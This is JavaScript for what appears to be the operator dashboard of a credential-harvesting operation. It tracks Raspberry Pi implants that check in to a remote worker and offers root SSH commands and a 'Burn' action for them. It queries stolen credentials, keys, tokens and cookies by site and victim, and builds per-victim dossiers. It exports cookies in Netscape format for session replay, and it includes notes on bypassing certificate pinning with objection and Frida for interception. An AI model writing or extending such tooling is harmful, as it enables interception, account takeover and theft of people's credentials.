
function cookiesToNetscape(cookieHeader, domain) {
  // cookieHeader: "a=1; b=2"
  const lines = ["# Netscape HTTP Cookie File"];
  const parts = String(cookieHeader || "").split(";").map((s) => s.trim()).filter(Boolean);
  for (const part of parts) {
    const eq = part.indexOf("=");
    if (eq < 0) continue;
    const name = part.slice(0, eq).trim();
    const val = part.slice(eq + 1).trim();
    const d = domain || "";
    lines.push([d, "TRUE", "/", "FALSE", "0", name, val].join("\t"));
  }
  return lines.join("\n");
}

const content = document.getElementById("content");
const title = document.getElementById("view-title");
const pollPill = document.getElementById("poll-pill");
const toastEl = document.getElementById("toast");
let view = "pis";
let pollTimer = null;

function toast(msg) {
  toastEl.textContent = msg;
  toastEl.classList.add("show");
  setTimeout(() => toastEl.classList.remove("show"), 1800);
}

function esc(s) {
  const d = document.createElement("div");
  d.textContent = s == null ? "" : String(s);
  return d.innerHTML;
}

function fmtTs(ts) {
  if (!ts) return "—";
  try {
    return new Date(Number(ts)).toISOString().replace("T", " ").slice(0, 19);
  } catch {
    return String(ts);
  }
}

async function renderPis() {
  title.textContent = "Online Pis";
  let rows = [];
  try {
    rows = await window.harvest.pis();
  } catch (e) {
    content.innerHTML = `<div class="empty">Failed to load Pis: ${esc(e.message)}<br>Check Settings.</div>`;
    return;
  }
  const online = rows.filter((p) => p.online).length;
  pollPill.textContent = `${online} online / ${rows.length} known`;
  pollPill.className = "pill" + (online ? " live" : "");

  if (!rows.length) {
    content.innerHTML = `<div class="empty">No Pis have checked in yet. Deploy a Pi and ensure heartbeat reaches the Worker.</div>`;
    return;
  }

  content.innerHTML = `<div class="cards">${rows
    .map((p) => {
      const ssh = p.ssh || (p.tailscale_ip ? `ssh root@${p.tailscale_ip}` : `ssh root@${p.hostname}`);
      return `<div class="card">
        <h3><span class="dot ${p.online ? "on" : ""}"></span>${esc(p.hostname)}</h3>
        <div class="meta">
          status: ${p.online ? "ONLINE" : "offline"}<br>
          last_seen: ${esc(fmtTs(p.last_seen))}<br>
          tailscale: ${esc(p.tailscale_ip || "—")}<br>
          public: ${esc(p.public_ip || "—")}<br>
          ssh: ${esc(ssh)}
        </div>
        <div class="actions">
          <button class="btn primary" data-copy="${esc(ssh)}">Copy SSH</button>
          <button class="btn" data-filter-pi="${esc(p.hostname)}">View harvest</button>
          <button class="btn" data-burn="${esc(p.hostname)}" style="border-color:#7f1d1d;color:#fca5a5">Burn</button>
        </div>
      </div>`;
    })
    .join("")}</div>`;

  content.querySelectorAll("[data-copy]").forEach((btn) => {
    btn.addEventListener("click", async () => {
      await window.harvest.copy(btn.getAttribute("data-copy"));
      toast("SSH command copied");
    });
  });
  
  content.querySelectorAll("[data-burn]").forEach((btn) => {
    btn.addEventListener("click", async () => {
      const host = btn.getAttribute("data-burn");
      if (!confirm("Request burn for " + host + "?")) return;
      try {
        const r = await window.harvest.burn(host);
        await window.harvest.copy(r.ssh_cmd || "");
        toast("Burn recorded — SSH cmd copied");
      } catch (e) {
        toast(String(e.message || e));
      }
    });
  });

  content.querySelectorAll("[data-filter-pi]").forEach((btn) => {
    btn.addEventListener("click", () => {
      view = "data";
      document.querySelectorAll(".nav-btn").forEach((b) => b.classList.toggle("active", b.dataset.view === "data"));
      renderData({ pi: btn.getAttribute("data-filter-pi") });
    });
  });
}

async function renderData(preset = {}) {
  title.textContent = "Harvest data";
  content.innerHTML = `
    <div class="toolbar">
      <input id="f-site" placeholder="site" value="${esc(preset.site || "")}">
      <input id="f-pi" placeholder="pi id" value="${esc(preset.pi || "")}">
      <input id="f-tid" placeholder="tid">
      <select id="f-type">
        <option value="">all types</option>
        <option>keys</option><option>creds</option><option>field</option>
        <option>cookies</option><option>storage</option><option>tokens</option><option>beacon</option>
      </select>
      <input id="f-q" placeholder="search data…">
      <input id="f-since" type="datetime-local">
      <input id="f-until" type="datetime-local">
      <button class="btn primary" id="f-go">Query</button>
      <button class="btn" id="f-cookies">Copy cookies JSON</button>
      <button class="btn" id="f-netscape">Copy Netscape</button>
      <input id="f-tid-dossier" placeholder="tid for dossier">
      <button class="btn" id="f-dossier">Open dossier</button>
      <select id="f-pri"><option value="">any priority</option><option value="40">≥40</option><option value="60">≥60</option><option value="80">≥80</option></select>
    </div>
    <div id="table-wrap"><div class="empty">Run a query</div></div>`;

  const run = async () => {
    const params = {};
    const site = document.getElementById("f-site").value.trim();
    const pi = document.getElementById("f-pi").value.trim();
    const tid = document.getElementById("f-tid").value.trim();
    const type = document.getElementById("f-type").value;
    const q = document.getElementById("f-q").value.trim();
    const since = document.getElementById("f-since").value;
    const until = document.getElementById("f-until").value;
    if (site) params.site = site;
    if (pi) params.pi = pi;
    if (tid) params.tid = tid;
    if (type) params.type = type;
    if (q) params.q = q;
    const pri = document.getElementById("f-pri") && document.getElementById("f-pri").value;
    if (pri) params.min_priority = pri;
    if (since) params.since = new Date(since).getTime();
    if (until) params.until = new Date(until).getTime();
    params.limit = 300;
    const wrap = document.getElementById("table-wrap");
    try {
      const rows = await window.harvest.query(params);
      window.__lastRows = rows;
      if (!rows.length) {
        wrap.innerHTML = `<div class="empty">No rows</div>`;
        return;
      }
      wrap.innerHTML = `<table class="data"><thead><tr>
        <th>time</th><th>type</th><th>site</th><th>pi</th><th>tid</th><th>ip</th><th>data</th>
      </tr></thead><tbody>
      ${rows
        .map(
          (r) => `<tr>
          <td class="mono">${esc(fmtTs(r.ts))}</td>
          <td><span class="badge ${esc(r.type)}">${esc(r.type)}</span></td>
          <td>${esc(r.site || "")}<div class="meta">${esc(r.path || "")}</div></td>
          <td class="mono">${esc(r.pi || "")}</td>
          <td class="mono">${esc(r.tid || "")}</td>
          <td class="mono">${esc(r.ip || "")}</td>
          <td class="mono">${esc(typeof r.data === "string" ? r.data : JSON.stringify(r.data))}</td>
        </tr>`
        )
        .join("")}
      </tbody></table>`;
    } catch (e) {
      wrap.innerHTML = `<div class="empty">${esc(e.message)}</div>`;
    }
  };

  document.getElementById("f-go").onclick = run;
  
  document.getElementById("f-netscape").onclick = async () => {
    const rows = (window.__lastRows || []).filter((r) => r.type === "cookies");
    let out = "";
    for (const r of rows) {
      let d = r.data;
      try { d = typeof d === "string" ? JSON.parse(d) : d; } catch (e) {}
      const c = (d && d.cookie) || "";
      out += cookiesToNetscape(c, r.site || "") + "\n";
    }
    await window.harvest.copy(out);
    toast("Netscape cookies copied");
  };
  document.getElementById("f-dossier").onclick = async () => {
    const tid = document.getElementById("f-tid-dossier").value.trim() || document.getElementById("f-tid").value.trim();
    if (!tid) { toast("tid required"); return; }
    try {
      const d = await window.harvest.dossier(tid);
      const wrap = document.getElementById("table-wrap");
      wrap.innerHTML = `<div class="card"><h3>Dossier ${esc(tid)}</h3>
        <div class="meta">sites: ${esc((d.sites||[]).join(", "))}</div>
        <h4>Creds</h4><pre class="mono">${esc(JSON.stringify(d.creds,null,2))}</pre>
        <h4>Cookies</h4><pre class="mono">${esc(JSON.stringify(d.cookies,null,2))}</pre>
        <h4>Keys</h4><pre class="mono">${esc(JSON.stringify(d.keys,null,2))}</pre></div>`;
    } catch (e) { toast(e.message); }
  };

  document.getElementById("f-cookies").onclick = async () => {
    const rows = (window.__lastRows || []).filter((r) => r.type === "cookies");
    const jar = rows.map((r) => {
      try {
        return JSON.parse(r.data);
      } catch {
        return r.data;
      }
    });
    await window.harvest.copy(JSON.stringify(jar, null, 2));
    toast("Cookie payloads copied");
  };
  if (preset.pi || preset.site) run();
}

async function renderStats() {
  title.textContent = "Stats";
  try {
    const rows = await window.harvest.stats();
    content.innerHTML = `<table class="data"><thead><tr><th>type</th><th>site</th><th>pi</th><th>count</th></tr></thead>
      <tbody>${rows
        .map(
          (r) =>
            `<tr><td>${esc(r.type)}</td><td>${esc(r.site)}</td><td class="mono">${esc(r.pi)}</td><td>${esc(r.c)}</td></tr>`
        )
        .join("")}</tbody></table>`;
  } catch (e) {
    content.innerHTML = `<div class="empty">${esc(e.message)}</div>`;
  }
}

async function renderNotes() {
  title.textContent = "Pinning notes";
  content.innerHTML = `<div class="card" style="max-width:720px">
    <h3>Certificate pinning (lab)</h3>
    <pre class="mono" style="white-space:pre-wrap">Android (rooted/emulator):
  objection -g &lt;package&gt; explore
  android sslpinning disable

Frida TrustManagerImpl bypass — lab only.
iOS: jailbreak + SSL Kill Switch / Frida nsspinningbypass.

Browser traffic after CA install is the reliable harvest path.
Pinned native apps need device control.</pre></div>`;
}

async function renderSettings() {
  title.textContent = "Settings";
  const cfg = await window.harvest.getConfig();
  content.innerHTML = `<div class="settings card" style="max-width:640px">
    <label>Worker URL</label>
    <input id="cfg-url" value="${esc(cfg.workerUrl || "")}" placeholder="https://harvest-api.xxx.workers.dev">
    <label>API key</label>
    <input id="cfg-key" value="${esc(cfg.apiKey || "")}" placeholder="same as wrangler secret API_KEY">
    <div style="margin-top:16px"><button class="btn primary" id="cfg-save">Save</button></div>
    <p class="meta" style="margin-top:16px">SSH tip: once a Pi is online on Tailscale, use the Copy SSH button on the Pis view. Prefer MagicDNS hostnames when enabled on your tailnet.</p>
  </div>`;
  document.getElementById("cfg-save").onclick = async () => {
    await window.harvest.setConfig({
      workerUrl: document.getElementById("cfg-url").value.trim(),
      apiKey: document.getElementById("cfg-key").value.trim(),
    });
    document.getElementById("footer-meta").textContent = "configured";
    toast("Saved");
  };
}

async function route() {
  if (view === "pis") await renderPis();
  else if (view === "data") await renderData();
  else if (view === "stats") await renderStats();
  else if (view === "notes") await renderNotes();
  else await renderSettings();
}

document.querySelectorAll(".nav-btn").forEach((btn) => {
  btn.addEventListener("click", () => {
    view = btn.dataset.view;
    document.querySelectorAll(".nav-btn").forEach((b) => b.classList.toggle("active", b === btn));
    route();
  });
});

document.getElementById("refresh-btn").onclick = () => route();

(async () => {
  const cfg = await window.harvest.getConfig();
  document.getElementById("footer-meta").textContent = cfg.workerUrl ? "configured" : "not configured";
  await route();
  pollTimer = setInterval(() => {
    if (view === "pis") renderPis();
  }, 10000);
})();
